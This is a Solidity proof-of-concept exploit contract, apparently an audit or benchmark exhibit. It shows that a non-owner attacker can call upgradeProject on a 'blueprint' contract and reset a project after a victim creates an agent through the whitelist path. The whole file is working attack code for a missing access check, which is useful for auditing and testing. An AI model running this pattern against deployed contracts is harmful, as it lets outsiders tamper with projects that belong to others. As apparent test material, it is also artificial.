// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_219_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);

        // Admin setup: NFT contract and whitelist so victim can create an agent.
        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);

        // Victim creates an agent through the whitelist-gated path.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsers(
            projectId, "base64Proposal", address(0), "serverURL", 1
        );
        require(requestID != bytes32(0), "victim creation failed");

        // Attacker (any EOA) resets the project state via upgradeProject.
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should be forbidden to non-owner");

        // Forbidden effect: the attacker can also directly invoke upgradeProject.
        vm.prank(attacker);
        blueprint.upgradeProject(projectId);
    }
}
